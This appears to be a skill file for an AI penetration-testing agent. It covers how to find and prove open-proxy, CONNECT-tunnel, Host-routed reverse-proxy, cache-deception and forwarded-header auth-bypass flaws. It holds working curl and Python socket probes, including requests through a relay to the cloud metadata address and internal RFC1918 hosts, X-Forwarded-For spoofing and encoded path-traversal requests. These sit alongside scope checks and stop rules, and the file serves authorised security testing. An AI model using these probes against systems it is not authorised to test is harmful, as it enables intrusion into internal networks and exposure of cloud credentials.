---
name: open-proxy
category: vulnerabilities
aliases: ["open-relay", "forward-proxy-misconfig", "proxy-pivot"]
description: Use when an endpoint may relay a request it was not asked to relay - a forward proxy on a non-proxy port, a CONNECT handler, a Host-routed reverse proxy, a URL-fetch or importer feature, or a proxy path in front of authenticated routes - and you must decide whether it reaches third-party hosts, internal networks, cached authenticated responses or a weaker auth path than the intended one.
depends_on: [ssrf, cache-poisoning, host-header-injection]
---

# Open proxy / relay

Prove an endpoint acts as an open proxy or relay for third-party or internal requests.

A proxy is interesting for one reason: it is a routing primitive. Every byte you send it is re-sent by
a machine somewhere you are not, with a source address, a header set and a trust position the target
granted that machine rather than you. The bug is not "the proxy answered"; the bug is "traffic from this
vantage point is trusted, and I choose where it goes".

That is also why the class is easy to overclaim. An internet-bound forward proxy with no internal reach
and only public content is an abuse and resource issue: informational, usually closed as such. The
finding exists only after one of the gates below is cleared with a captured artifact, so the impact gate
is a section of this file, not a footnote. The second half of the class is the same misconfiguration
from the other side: a proxy in front of authenticated routes that resolves the route differently than
the back end, or carries a header the back end trusts, which is where a relay becomes an auth bypass or
a cache deception.

## Ownership boundary

| Question | Owner |
|---|---|
| A URL-fetch, importer, preview, avatar or webhook sink is the primitive; the internal addressing ladder and metadata endpoints | `ssrf` |
| Abstract one-variable differential across two URL or header parsers | `parser-differential-kit` |
| A Host header changes routing and the app trusts it | `host-header-injection` |
| The response side: unkeyed input becomes a stored object served to others; key-versus-routing differential | `cache-poisoning`, `web-cache-deception` |
| Request framing disagreement across the proxy | `http-desync-and-cache` |

This file owns the proxy-shaped surfaces as a class: forward-proxy acceptance, CONNECT, destination
access control, vhost and Host-routed reverse proxies, host-selector parameters and path-embedded URLs,
proxy normalization versus cache keys, proxy-supplied identity and forwarded-header trust, routing
shadow, discovery, the bounded pivot, and the impact gate.

The overlap with `ssrf` has a rule: a URL-fetch feature is an SSRF sink first and an open proxy second,
when it will relay a *third party's* request rather than fetch a resource for its own rendering. If only
you benefit from fetching a URL, it is `ssrf`; if the relay serves arbitrary destinations or a cache or
auth control trusts the relayed path, it is this file.

## When to use

Use when at least two hold:

- The host answers on a proxy-shaped port or accepts an absolute URI in a request line, and the answer
  does not look like the application's own 404.
- A feature takes a destination as input: `url`, `uri`, `redirect`, `next`, `target`, `host`, `proxy`,
  `proxytohost`, `fetch`, `import`, `preview`, `webhook`, `avatar`, `feed`, `link`.
- The same app is reachable on more than one name or port, a `Via` or `X-Forwarded-*` header suggests a
  relay hop, or an authenticated route is also reachable through proxy-plumbing paths (`/proxy/`,
  `/fetch/`, `/_next/image`, `/render`, `/static/`).
- You have a collaborator (`oob_create`) and, when the claim involves a cached or authenticated
  response, a second identity (`obsidra_test_account`).

Do not start when:

- You cannot describe the access-control gap you expect to find. "It might be a proxy" is not a
  hypothesis; the relay destination and the trust position are.
- The only reachable destination is public content and the program excludes abuse-only reports: the
  honest verdict is a pass, recorded.
- Cleared internal reach would require scanning a network. Three destinations and one admin surface is
  the bound in this file; a sweep is how this class turns into an incident.
- The relay is the target's own documented product feature (a legitimate egress proxy on a provider
  domain): testing it is testing the product, and the program policy decides.

## Inputs

| Input | Source | Decides |
|---|---|---|
| The exact bytes a proxy would accept | `recon_run`, `list_assets`, `traffic_search` by host, `traffic_get` | Which relay surfaces exist, and the baseline request line |
| Destination reach | A collaborator URL, then three bounded internal addresses | The gate: public only, internal reach, or expected denial |
| Trust position of the proxy host | Error pages, metadata identity, redirects, `X-Forwarded-*` behavior | Whether the relay source address is privileged |
| Cache behavior | `Age`, `X-Cache`, `CF-Cache-Status`, `Vary`, then a clean refetch | Whether the relay path has a cache payoff |
| Policy bounds and a second identity | `program_intel` `action="scope"`; `obsidra_test_account` `action="plan"` then `action="register"` | What you may do to internal ranges, and whose data a claim touches |

Record the hypothesis first: the relay endpoint, the destination you expect it to accept, and the trust
that destination grants it.

## Mechanism table

| Mechanism | The assumption that breaks | What you observe | First test |
|---|---|---|---|
| Absolute-URI acceptance | Only a proxy reads a request line with a scheme and a host | A 200, a redirect, or the peer's own body for a host you named | Test 1 |
| CONNECT tunnel | The port is an application listener, not a tunnel endpoint | `200 Connection Established`, then TLS bytes to the destination | Test 2 |
| Destination ACL | The proxy is scoped to an allowlist | A collaborator host answers; an unlisted public host answers; internal hosts answer or are refused | Test 3 |
| Host-routed reverse proxy | The edge routes by the `Host` it was given, not by the name the user typed | An unknown `Host` reaches a vhost that never published that name | Test 4 |
| Host-selector parameter | The destination is fixed by the server | A parameter or path segment chooses the upstream host | Test 5 |
| Proxy normalization versus cache key | Every component parses the URL the same way | The proxy strips or decodes a segment that the cache keyed literally | Test 6 |
| Forwarded-header trust | The back end sees only requests from trusted clients | `X-Forwarded-For`, `X-Real-IP`, `X-Original-URL`, `X-Forwarded-Host` change the decision | Test 7 |
| Proxy-supplied identity | The credential belongs to the caller | The relayed request carries a service token or management identity | Test 3 |
| Routing shadow | The protected rule is the only route to the back end | The same back end is reachable through a weaker rule, another name, or the origin | Test 7 |
| Relay as a network position | Reachability is about the attacker's network | The proxy reaches a segment you cannot, and the destination trusts its address | Test 8 |

## Discovery signals

| # | Signal | Where to find it | Why it matters |
|---|---|---|---|
| 1 | A proxy-shaped port answers and is not the app | 3128, 8080, 8888, 8118, 1080, 8889, 911 | A default forward proxy is bidirectional |
| 2 | Absolute URI in the request line is accepted | raw socket to an uncertain port | The listener is a proxy, not an origin |
| 3 | `407 Proxy Authentication Required` with `Proxy-Authenticate` | any proxied request | A proxy with auth is a policy to bypass |
| 4 | `Via` header, or error pages naming Squid, tinyproxy or an upstream | responses | Names the hop and its implementation |
| 5 | A `Host` you did not publish still routes | `Host: <token>.<collaborator-host>` | Open reverse proxy, the commonest real shape |
| 6 | Two names or ports serve the same app with different auth | inventory | The weaker route defines the security |
| 7 | `X-Cache`, `Age`, `CF-Cache-Status` beside a proxy path | response headers on the relay route | A relayed authenticated response may be stored |
| 8 | Non-proxy ports accepting `CONNECT` | raw `CONNECT host:443 HTTP/1.1` | A tunnel with no allowlist is the gate cleared |

Signals 1 to 5 are inventory. A finding needs the destination reach and the trust statement, never a
signal alone.

## Probe harness

The image has no Burp and no open-proxy scanner, so the path is plain `curl` for anything a proxy-shaped
client can express, `python3` stdlib sockets for exact request lines a library would rewrite, `nc`
(netcat-openbsd) for a one-shot hand probe, and `nmap` with its shipped `http-open-proxy` NSE script.

Rules for every test: one unique marker per probe so a cached or replayed answer cannot pass for a fresh
one; send the decision request twice, through the relay and straight at the app, since the pair is the
evidence; keep the exact request line, because a library that rewrites `GET http://h/ HTTP/1.1` into
origin form has not tested the relay; one destination class per probe; close the connection after the
proof.

```bash
# Capability check. Every block in this file uses only these.
command -v curl nc nmap python3

# One hand probe, raw, so the request line is exactly what you wrote.
printf 'GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nConnection: close\r\n\r\n' \
  | nc -w 6 TARGET_HOST 3128 | sed -n '1,12p'
```

```python
# /tmp/relay_probe.py - the harness every test below imports.
# Sends exact bytes, prints as repr so a stray proxy banner or a rewritten
# request line stays visible.
import socket, ssl, time

HOST = "target.example"
MARK = "obs-4f21"

def raw(port, data, host=HOST, tls=False, wait=1.2, read=65535):
    s = socket.create_connection((host, port), timeout=8)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    s.sendall(data)
    time.sleep(wait)
    s.settimeout(6)
    try:
        return s.recv(read)
    except socket.timeout:
        return b"<no bytes before timeout>"
    finally:
        s.close()

def show(label, blob):
    print("---", label, "---")
    print(repr(blob.split(b"\r\n\r\n", 1)[0][:1200]))
```

```python
# The first differential, in place. A proxy answers the absolute form and
# usually its own app's 404 to origin form; an origin does the reverse.
abs_uri = (f"GET http://example.com/{MARK} HTTP/1.1\r\n"
             f"Host: example.com\r\nConnection: close\r\n\r\n").encode()
origin = (f"GET /{MARK} HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n").encode()
show("absolute-uri", raw(3128, abs_uri))
show("origin-form", raw(3128, origin))
```

## Test 1: Does the port act as a forward proxy

Send an absolute-URI request naming a host you control or a public host, and an origin-form request as
the control. Three outcomes are worth recording: the peer relays (it fetched the named host), the peer
answers as a proxy but refuses this destination (an ACL exists, so Test 3 maps it), or the peer answers
as an ordinary web server.

```bash
# curl expresses the absolute form itself when told to use a proxy.
curl -s -o /tmp/relay_body -D /tmp/relay_hdr \
  -x http://TARGET_HOST:3128 https://example.com/ \
  -w 'code=%{http_code} bytes=%{size_download} ip=%{remote_ip}\n'
sed -n '1,12p' /tmp/relay_hdr

# The control: the same URL fetched without the proxy.
curl -s -o /dev/null -w 'direct=%{http_code} ip=%{remote_ip}\n' https://example.com/
```

```python
# Exact absolute URI, with a marker path the destination will echo in its 404.
abs_uri = (f"GET http://example.com/{MARK} HTTP/1.1\r\n"
             f"Host: example.com\r\nProxy-Connection: keep-alive\r\n"
             f"Connection: close\r\n\r\n").encode()
show("relay", raw(3128, abs_uri))
show("control-origin-form", raw(3128, origin))
```

Read the answer, not just the code:

- The destination's own error page naming your marker path: the proxy relayed. That is the primitive.
- `400 Bad Request` with the proxy's banner, plus a working origin-form request: a proxy with a
  request-shape policy, not an app.
- `403` or `407`: an access control exists. Test 3 maps what it allows; a denial is not a dead class.
- The app's normal page for both forms: the port is not a proxy. Record the pass.

Vary the destination position next, since string filters live here; Test 3 covers them.

## Test 2: CONNECT and the tunnel

`CONNECT` is the strongest primitive in the class. A `200 Connection Established` is a bidirectional
byte pipe: whatever you speak next leaves from the proxy's address. `curl -p` uses it for HTTPS through
an HTTP proxy, so a successful `-p` fetch already proves CONNECT was accepted.

```bash
# curl drives CONNECT when -p (--proxytunnel) is set.
curl -s -p -x http://TARGET_HOST:3128 https://example.com/ \
  -o /dev/null -w 'connect_tunnel=%{http_code} ip=%{remote_ip}\n'
```

```python
# Raw CONNECT: the status line is the entire answer you need first.
connect = (f"CONNECT example.com:443 HTTP/1.1\r\n"
             f"Host: example.com:443\r\n\r\n").encode()
show("connect", raw(3128, connect))

# Bounded: CONNECT to a port that should not be tunneled, one probe only.
connect_internal = (f"CONNECT 10.0.0.1:443 HTTP/1.1\r\n"
                      f"Host: 10.0.0.1:443\r\n\r\n").encode()
show("connect-internal", raw(3128, connect_internal))
```

- `200 Connection Established` then a TLS handshake you complete: full tunnel, and the destination's
  identity and trust position now decide severity.
- `403`/`405` for `CONNECT` but absolute-URI works: HTTP-only forward proxy; Test 1 is your primitive.
- `400` for both, with the app answering origin-form: not a proxy.

RFC 9110 allows `CONNECT` only for a tunnel, and many edges require an authority that resolves to an
allowed port. If CONNECT is refused but the edge advertises HTTP/2 or HTTP/3, record the tunnel question
as unresolved rather than negative: RFC 8441 extended CONNECT over H2 and RFC 9220 over H3 are a
separate acceptance path, and `http3-stream-smuggling` covers the `:protocol` shape.

## Test 3: Destination posture and the reach ladder

This is the impact gate. Six destinations in ascending order of consequence; send at most one probe
per class and stop climbing as soon as the class you need for the claim is proved.

| Rung | Destination you send | What a positive answer proves |
|---|---|---|
| 1 | A host you control with a collaborator or your own listener | The proxy relays to arbitrary third parties |
| 2 | A second public host unrelated to the first | No destination allowlist, not a single-host fetch feature |
| 3 | A public IP literal for the same host | The filter is name-based, not address-based |
| 4 | The proxy host's own address on another port | The relay reaches its own loopback services |
| 5 | One RFC1918 address on one port | Internal reach; the trust position question becomes live |
| 6 | The link-local metadata address, one path | Cloud identity of the relay host |

One probe per rung, one port, stopping at the rung your claim needs; rungs 5 and 6 carry a stop rule in
the safety section.

```bash
# Rung 1: collab host first, through the relay. The hit is the prove.
# Platform: oob_create purpose="open forward proxy reaching arbitrary hosts" ttl_minutes=30
# Paste the returned url and token below, then read the hit after the probe.
curl -s -x http://TARGET_HOST:3128 "http://COLLAB_HOST/oob/TOKEN?m=$MARK" \
  -o /dev/null -w 'rung1=%{http_code}\n'

# Rung 3 and 4: literal address, and the relay's own name from a second angle.
curl -s -x http://TARGET_HOST:3128 "http://203.0.113.10/$MARK" -o /dev/null -w 'rung3=%{http_code}\n'
curl -sk -x http://TARGET_HOST:3128 "https://TARGET_HOST:8443/" -o /dev/null -w 'rung4=%{http_code}\n'
```

```python
# Rung 5 and 6 written as exact request lines, one each, then stop.
rungs = {
    "rfc1918": f"GET http://10.0.0.5:80/{MARK} HTTP/1.1\r\nHost: 10.0.0.5\r\nConnection: close\r\n\r\n",
    "metadata": f"GET http://169.254.169.254/latest/meta-data/hostname HTTP/1.1\r\n"
                  f"Host: 169.254.169.254\r\nConnection: close\r\n\r\n",
}
for name, text in rungs.items():
    show(name, raw(3128, text.encode()))
```

How to read a rung: a body, a redirect or a status the destination owns proves reach, while a proxy
banner means the refusal came from the proxy and the destination was never contacted. A long hang then
a timeout is reachability evidence but weaker than a body, so call it a lead. An instant `403` from the
proxy is the ACL refusing, which is a control and narrows where the allowlist lives.

Rung 5 is where the class changes from abuse to a real finding, and rung 6 is where it becomes an
incident if the identity is live. Do not read more of the metadata tree than the identity document:
one path proves the relay's identity is reachable, and everything past it is a credential theft you did
not need to commit.

## Test 4: The Host-routed reverse proxy

This is the shape that is actually everywhere, and it is invisible to a port scan. The edge is a load
balancer or CDN that routes by `Host`, and a vhost never published on that address still answers. Two
variants: an arbitrary `Host` is forwarded to a default back end, or the `Host` selects the back end.

```bash
# Unique token as the Host: the collaborator DNS log is the proof that a name
# the target never published was routed, not merely reflected.
# Platform: oob_create purpose="vhost routing with attacker Host header" ttl_minutes=30
curl -s -H "Host: TOKEN.COLLAB_HOST" https://TARGET_HOST/ \
  -o /tmp/host_body -w 'host_routed=%{http_code} bytes=%{size_download}\n'
head -c 300 /tmp/host_body

# The control pair: the real name, and a name that cannot resolve.
curl -s -H "Host: TARGET_HOST" https://TARGET_HOST/ -o /dev/null -w 'real=%{http_code}\n'
curl -s -H "Host: nonexistent-MARK.invalid" https://TARGET_HOST/ -o /dev/null -w 'bogus=%{http_code}\n'
```

```python
# Absolute URI plus a differing Host: this is the request the cache and the
# router can read differently, and it is not expressible through curl -x cleanly.
split = (f"GET http://internal-name.invalid/{MARK} HTTP/1.1\r\n"
           f"Host: public-name.example\r\nX-Forwarded-Host: {MARK}.example\r\n"
           f"Connection: close\r\n\r\n").encode()
show("abs-uri-plus-host", raw(80, split, tls=False))
```

What counts as a result: the collaborator resolves or receives the request (the edge resolved a Host it
was handed), a different product answers an unpublished name (a default vhost), or the same app answers
with a different auth outcome (routing shadow, Test 7). A token reflected in the normal page is not
routing.

## Test 5: Host-selector parameters and path-embedded URLs

When a parameter or path segment chooses the upstream, the endpoint is a proxy with an extra step, and
`ssrf` owns the sink mechanics. This file owns the consequence: whether the chosen upstream is a service
the caller was never meant to address, and whether it sits in a trust zone.

```bash
# The parameter names seen in the corpus and in the wild: proxytohost, upstream,
# backend, target, dest, host, url, u, redirect. One at a time, marker per call.
curl -s "https://TARGET_HOST/api/proxy?proxytohost=COLLAB_HOST&m=$MARK" \
  -o /tmp/p1 -w 'param_proxytohost=%{http_code}\n'
curl -s "https://TARGET_HOST/api/render?url=https://COLLAB_HOST/oob/TOKEN&m=$MARK" \
  -o /tmp/p2 -w 'param_url=%{http_code}\n'
```

```python
# Path-embedded target, as the reverse-proxy path form and as the encoded form.
paths = [
    f"/proxy/http://COLLAB_HOST/oob/TOKEN?m={MARK}",
    f"/proxy/http:%2F%2FCOLLAB_HOST%2Foob%2FTOKEN?m={MARK}",
    f"/fetch/https://COLLAB_HOST/oob/TOKEN",
]
for p in paths:
    text = f"GET {p} HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n".encode()
    show(p.split("/")[1], raw(443, text, tls=True))
```

The gate is the same as Test 3: a collaborator hit proves the parameter selects a destination, and the
upstream's identity plus the caller's authorization decide whether it is a finding. A sibling-name sweep
inside one service class is `ssrf` method; it matters here only because the chosen upstream may itself
be a proxy, which is how one relay becomes a chain of two.

## Test 6: Relay normalization, cache keys and deception

A proxy reads the URL to decide where to forward and a cache reads it to decide what to store, so any
disagreement about a delimiter, an encoded segment or a trailing dot is a stored object the origin never
intended to publish. The payload side is `cache-poisoning` and `web-cache-deception`; this test
establishes only which parser the relay is and whether its normal form differs from the key.

```bash
# Baseline: is the relayed path cacheable at all? Two fetches, no marker.
curl -s -D - "https://TARGET_HOST/static/app.js" -o /dev/null | grep -iE 'age|x-cache|cache-control|vary'
curl -s -D - "https://TARGET_HOST/static/app.js?b=$MARK" -o /dev/null | grep -iE 'age|x-cache'

# The proxy path keeps a static-looking prefix while the origin resolves deeper.
curl -s -D - "https://TARGET_HOST/static/..%2Faccount/profile?b=$MARK" -o /tmp/d1 | head -12
```

```python
# One delimiter, two consumers: an encoded segment the proxy may decode before
# forwarding while the cache keyed it literally, then the same path via the
# relay port. Compare the status lines, not the bodies.
candidate = (f"GET https://TARGET_HOST/static/%2e%2e/account/profile?m={MARK} HTTP/1.1\r\n"
               f"Host: TARGET_HOST\r\nConnection: close\r\n\r\n").encode()
show("relay-normalised", raw(443, candidate, tls=True))
via_relay = (f"GET http://TARGET_HOST/static/%2e%2e/account/profile HTTP/1.1\r\n"
               f"Host: TARGET_HOST\r\nConnection: close\r\n\r\n").encode()
show("via-relay", raw(3128, via_relay))
```

A finding needs the clean refetch: fetch the same URL with no cookies from a second identity or client
and get the authenticated object you did not request. `Age` on a marker URL you just introduced, with no
upstream change, is a lead, not proof.

## Test 7: Auth bypass through proxy paths

Three families, all of them "the back end believes something about the request that the client chose".

**Forwarded-header trust.** The back end sees a source address it trusts and reads the original client
from a header. If the relay passes the client's own header through, the caller picks its identity. Probe
one header at a time with an observable effect: a 403 turning 200, a rate limit keyed by address, a geo
decision.

```bash
curl -s -o /dev/null -w 'plain=%{http_code}\n' https://TARGET_HOST/admin/
curl -s -o /dev/null -w 'xff=%{http_code}\n' -H 'X-Forwarded-For: 127.0.0.1' https://TARGET_HOST/admin/
curl -s -o /dev/null -w 'xri=%{http_code}\n' -H 'X-Real-IP: 127.0.0.1' https://TARGET_HOST/admin/
curl -s -o /dev/null -w 'xou=%{http_code}\n' -H 'X-Original-URL: /admin/' https://TARGET_HOST/
```

```python
# Both headers at once, and the duplicate-header form a proxy may join differently
# from the back end: the join is where the trust decision and the ACL diverge.
hdr = (f"GET /admin/ HTTP/1.1\r\nHost: {HOST}\r\n"
         f"X-Forwarded-For: 203.0.113.9\r\nX-Forwarded-For: 127.0.0.1\r\n"
         f"X-Original-URL: /admin/\r\nConnection: close\r\n\r\n").encode()
show("dup-xff", raw(443, hdr, tls=True))
```

**Routing shadow.** The auth and WAF rules are edge policy; the back end may be reachable through a rule
that has neither. Enumerate the names and ports that reach the same back end, then compare controls: the
direct origin name, an alternate listener, an internal-looking name that resolves publicly, or the same
path under a proxy prefix.

**Proxy-carried identity.** Some relays attach their own credential, and the shape is that the request
the origin logged carried a bearer or cookie that is not yours. Capture that difference explicitly: it
separates "I can reach it" from "I act as the machine".

Every claim in this test needs the identity pair: your request, and the same request through the proxy
path with the same identity. If both answer the same, there is no bypass to report.

## Test 8: The bounded internal pivot

Once internal reach is proved at rung 5, the remaining question is what the trust position buys. The
corpus case is instructive: an open Squid was graded low until the tester enumerated internal web
services through it and found an unauthenticated administrative console. The pivot was the finding.

```bash
# One internal destination, one path: what is at the other end of the rung-5 answer.
curl -s -x http://TARGET_HOST:3128 "http://10.0.0.5/" -o /tmp/int1 -w 'int_root=%{http_code} bytes=%{size_download}\n'
head -c 400 /tmp/int1
```

The stop rules are the test: one service, two paths, no directory brute force, no port sweep, no
credential attempt. A password-protected internal service makes the finding "internal service reachable
through the relay", not a bypass. If it answers without one, capture the page and the request that
produced it and stop: a console reached is the end of the chain.

Recovering internal addressing is the part with no in-image shell. The corpus case used ICMP
record-route from the proxy host; from outside you recover addresses from what the proxy and the
internal services leak: an error page naming an upstream, a redirect to an internal name, a manager page
listing peers, a metadata identity document, or a Host header the service echoes. Record which leak
produced the address, because that leak is part of the finding.

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **Does anything accept a proxy-shaped request?** Absolute-URI or `CONNECT` on any port. If nothing
   does, check the Host-routed shape (Test 4) before closing, because it is often the only one present.
2. **Which primitive?** Full forward proxy (absolute-URI and CONNECT), HTTP-only proxy, tunnel-only,
   reverse-proxy vhost, or a host-selector parameter. The primitive decides which tests can pay.
3. **What does the destination ACL allow?** Climb Test 3 one probe per rung, stopping at the rung your
   claim needs. A public-only relay is the honest low-impact answer.
4. **Is rung 5 or 6 positive?** Then the impact question is the trust position: what does the
   destination grant a request from the proxy's address? Run Test 8 bounded.
5. **Is there a cache header on the relayed path?** Test 6 runs before any more probes: a stored object
   changes who is affected, and the answer is only valid on an unimportant key.
6. **Does a proxy path bypass an auth control?** Test 7 with the identity pair. No pair, no bypass.
7. **Can the impact be stated as one sentence with an artifact behind each noun?** If not it is a lead:
   record the fact, name the missing artifact, and stop.

## Validation

1. Prove the primitive byte for byte: the request line you sent and the peer's status line, both for the
   proxy case and the app case.
2. Prove the destination: a collaborator hit, the destination's own distinctive content, or a redirect
   chain that names it. A proxy banner is not the destination.
3. Prove the access-control gap: a destination the policy should have refused answered, or one a
   fixed-allowlist feature cannot address answered.
4. Prove the trust position for any internal claim: the internal service answered, and a pre-probe from
   your own host is the control that makes it impossible from your network.
5. Prove the auth or cache claim with the identity pair, then reproduce once bounded: same class, same
   marker scheme, no escalation.

## False positives

- An endpoint that fetches a fixed, allowlisted host is not open. The control is the second
  destination: if only one name is reachable, it is a configured integration.
- A reverse proxy that answers every `Host` with the same default site is not an open proxy; nothing
  was routed.
- Your own token reflected in a page is not routing, and a `200` from a proxy's own error page is not a
  relayed success. Read the body, and check `Via` and `Server`.
- A timeout is neither a refused destination nor a reachable one. It is a lead; say so.- A tunnel that establishes and then dies at the destination's TLS layer proves the tunnel and nothing
  else; the destination's service is a separate claim.
- An open proxy on public content with no internal reach and no privileged source address is
  informational. It is the commonest false positive in the class because the primitive is real.
- Another tenant's content in a cached response you fetched through the proxy is an incident window:
  stop and report, do not build a larger sample.
- A `407` is a policy, not a vulnerability. A proxy that requires credentials is testable only if you
  are authorised to use it.

## Chain to impact

**Open proxy to internal network to administrative access.** Rung 5 reach plus one internal service
that answers unauthenticated. The report is the chain: the relay, the reach, the console.

**Open reverse proxy to vhost discovery to forgotten application.** The routing answers a name nobody
published, and that vhost is an older build with the auth of its era: `vendor-021` routing shadow meeting
`synack-044` front-end fragmentation.

**Proxy trust to auth bypass to account takeover.** The destination maps the source address to a tenant
or an admin role, or trusts a forwarded header. The pair of requests is the whole finding.

**Relay to cache deception to authenticated data.** The relay's normal form differs from the cache key,
so an authenticated response is stored under a key you can fetch; the payload belongs to
`web-cache-deception` and the parser difference is established here in Test 6.

**Relay to credential exposure, or to a second relay.** A positive metadata rung with a live identity is
`ssrf` impact with a proxy primitive: stop and report. If the upstream is itself a proxy, state both hops
and its network owner.

## Evidence bar

A finding needs six artifacts; missing one downgrades it to a lead.

| Artifact | What it must show | Source |
|---|---|---|
| Relay request | The exact request line and headers that the proxy accepted | Local `repr()` transcript; `traffic_get` |
| Relay control | The same goal attempted without the relay, failing or behaving differently | Second request, direct |
| Destination proof | The destination's own bytes, or a collaborator hit with `remote_addr` and `User-Agent` | `oob_hits`; response body |
| Access-control gap | The policy the destination should have applied, and the request that was not subject to it | `program_intel` scope or policy text plus the probe |
| Trust position | What the destination granted a request from the proxy address, with the direct-from-you control | Test 8 pair |
| Impact | Whose data, which privilege, or which network segment, in one sentence with an artifact per noun | The four rows above |

Leads only, never findings: a proxy-shaped port; a `Via` header; a `407`; a reflected token; a timeout;
the proxy's own error page; an internet-bound relay with no internal reach; a metadata path that answered
but whose value you did not need.

## Platform execution path

1. `chain-building` with `vulnclass="open-proxy"` for the chain skeleton and proof bar; pass `text`
   with the feature description when the name does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` to confirm every host, port and
   internal-probing question is in scope and payable; `action="detail"` when policy bounds reach.
3. `traffic_search` with `host` and `contains` (`proxy`, `fetch`, `import`, `preview`, `render`) or
   `body_contains` (`proxytohost`, `upstream`, `backend`) for the request that already used a
   destination parameter; `traffic_get` with the row `id`; `traffic_blob` with the `hash` when the body
   was truncated. Proxied exchanges through an external client are not in the store, so the local
   transcript stays the primary artifact.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`, then `action="register"` with
   `max_accounts=2` when the claim needs a second identity; `action="list"` with `reveal=true` only for
   replay; `action="delete"` at the end.
5. `oob_create` with a `purpose` naming the relay destination question and a short `ttl_minutes`; read
   `configured` first, then `oob_hits` with `token`, `after_id` and `wait_seconds` until a hit or the
   budget ends. Quote `remote_addr`, `user_agent` and headers in the finding.
6. `browser_session` `action="open"`, then `action="navigate"` with the relay URL when a browser must
   follow a redirect chain or render the destination, `action="checkpoint"` and `action="screenshot"`
   for evidence, `action="har"` when request order is the point.
7. `insert_assets` for the relay surface: one `endpoint` asset with `url`, upper-case `method` and
   `params` as `{location, name, value, type}`; an internal `service` asset only when a probe proved it.
8. `record_fact` once per verdict: `summary` the classification, `detail` the primitive, rung and exact
   bytes, `evidence` the line with the destination's proof or the collaborator hit, `confidence`
   `observed` or `inferred`. A host tested and clean is a fact too. A blocked lane is a fact with its
   reopen condition, not silence.
9. `report_finding` with `vulnclass` (not `open-proxy` when a sharper proved impact exists), a
   title-style `name` within 96 characters, `severity`, `summary`, `evidence`, `description` (why the
   relay accepted the destination), `impact` (whose data, which privilege, which segment) and
   `remediation`; `traffic_refs` roles `baseline`, `proof`, `verification`, `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` and the verified refs; then
    `get_finding_traffic` and `update_finding_report` with the `evidence_version` actually read, after
    `list_findings` or `list_task_findings` rules out a duplicate family.
11. `honeypot_check` before the first probe on an unfamiliar host; `update_finding_escalation` and
    `confirm_finding_escalation` when the chain reaches internal systems or another tenant's data.

## Safety and stop rules

1. Three internal destinations maximum, one probe each, one port each. The proof of internal reach is
   one request; a sweep is a different, unauthorised act.
2. One metadata path, the identity document. Do not read credentials because the relay could, and do not
   attempt authentication against internal services: a login page reached is the finding, a password
   tried against it is scope expansion.
3. Never leave a tunnel open, never relay anything but your own requests, and never use a discovered
   proxy to reach a host outside scope or for your own egress.
4. Stop on the first sign of production dependence: another tenant's data, a live session, a monitoring
   alert page, or a host answering as a production control plane. Record the window and stop.
5. Do not test a proxy that requires credentials unless the program authorises it, and never with
   credentials you found rather than issued. After twenty probes on one host with nothing but refusals,
   record the lane as a pass: a refusal is a result.

When the safe test is impossible the verdict is a recorded blocked fact:
`record_fact(summary="open-proxy lane blocked: internal reach would require network enumeration",
detail="relay primitive confirmed at rung 4; rung 5 needs a scan the program does not authorise",
confidence="observed")`. Reopen with a narrower scope, a named destination, or approval.

## Anti-patterns

- Reporting a proxy-shaped port as an open proxy, or a fixed-allowlist integration as open. The
  primitive is the start of the chain and the second destination is the test.
- Reading an internal service's content past the page that proves reach, or scanning an internal range
  "to map it properly". That is the line between a finding and an incident.
- Using a discovered proxy for your own egress: it pollutes someone's logs and is not authorised.
- Calling a reflection a routing result, or ignoring the cache header on the relayed path: it changes who
  is affected, hence the severity, hence whether the report is payable.
- Writing "open proxy" as the finding when the chain was the finding.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-028` | An internet-exposed Squid on 3128 was graded as access control, but a default forward proxy is bidirectional; record-route recovered internal addressing and an appliance console answered without a password. Basis of the impact gate and Test 8. |
| `vendor-003` | Open reverse-proxy detection by pointing a unique `Host` at a collaborator. Basis of Test 4. |
| `synack-047` | A `proxytohost` parameter chose the internal destination and a fetch endpoint proxied past a response-shape filter. Basis of Test 5. |
| `synack-009` | Access control enforced at a different layer than the client talks to: the gate sat on the index, sub-paths answered, the response carried other principals' tokens. Basis of Test 7 and the identity pair. |
| `vendor-021` | An ALB rule chain leaves the same target group reachable through a weaker rule, another listener, or the origin directly. Basis of routing shadow. |
| `synack-044` | Many front ends over one back end, each with hand-rolled auth, and a token accepted from a header alone. Basis of proxy-path enumeration. |
| `vendor-001` | Cache key and cache rules are computed by a different URL parser than the origin's router, so one delimiter decides what is stored under which key. Basis of Test 6. |
| `synack-024` | A cache keys only some request parts, so a reflected part outside the key is served to other clients. Basis of the clean-refetch proof. |
| `vendor-009` | A path-prefix cache rule plus a CDN that did not normalize an encoded traversal stored an authenticated response under a fetchable key. Basis of relay-to-deception. |
| `vendor-005` | The 2025 index names HTTP/2 CONNECT as live and argues for channel-first testing. Basis of treating an H2 or H3 tunnel as a separate acceptance question. |
| `given-011` | A substring host check is not a host identity check. Basis of the destination-position variants. |
| `vendor-025` | A library joined a trusted base URL with an attacker path and `//evil.com` replaced the authority. Basis of Test 5's path forms. |

## Handoff

| Directory | What it owns after this skill |
|---|---|
| `ssrf` | Fetch-sink mechanics, the internal addressing ladder, metadata extraction |
| `cache-poisoning`, `web-cache-deception` | Unkeyed-input discovery, the stored payload, and the key-versus-routing differential |
| `host-header-injection` | Host header as a standalone injection rather than a routing selector |
| `http-desync-and-cache` | Framing disagreement across the relay hop |
| `auth-bypass` | The authorization model once a bypass is proved through a proxy path |
| `class-evidence-gate`, `coverage-and-stops` | Turning the six artifacts into an accepted finding, and recording the rungs tried |

## Exit criteria

- The primitive is named, forward proxy, tunnel, vhost router or host selector, with the transcript.
- The destination rung reached is recorded, with the exact destination each probe used, and the
  access-control gap is stated as a policy plus the request that escaped it.
- Any internal claim has the direct-from-you control that fails while the relay succeeds; any auth or
  cache claim has the identity pair, and the second identity is yours.
- No internal sweep, no credential attempt, no open tunnel left behind.
